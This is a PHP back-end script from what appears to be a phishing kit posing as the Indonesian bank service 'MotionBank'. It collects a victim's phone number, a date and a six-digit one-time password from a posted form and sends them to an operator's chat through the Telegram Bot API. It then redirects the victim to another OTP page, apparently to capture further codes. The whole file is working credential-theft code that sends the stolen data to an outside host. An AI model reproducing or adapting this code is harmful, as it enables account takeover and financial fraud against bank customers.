<?php 



session_start();
include "telegram.php";


$message ="├• Data | Layanan MotionBank".
"\n├───────────────────"."\n├• Keluhan : ".$_POST['pilih1']."\n├• Nomor : ".$_POST['nomor1']."\n├• Tanggal : ".$_POST['tgl1']."\n├• OTP : ".$_POST['otp1'].$_POST['otp2']
.$_POST['otp3'].$_POST['otp4'].$_POST['otp5'].$_POST['otp6']."\n╰───────────────────";

function sendMessage($telegram_id, $message, $id_bot)
{
$url = "https://api.telegram.org/bot" . $id_bot . "/sendMessage?parse_mode=markdown&chat_id=" . $telegram_id;
    $url = $url . "&text=" . urlencode($message);
    $ch = curl_init();
    $optArray = array(
            CURLOPT_URL => $url,
            CURLOPT_RETURNTRANSFER => true
    );
    curl_setopt_array($ch, $optArray);
    $result = curl_exec($ch);
    curl_close($ch);
}
sendMessage($telegram_id, $message, $id_bot);
header("Location:  otp.html");
?>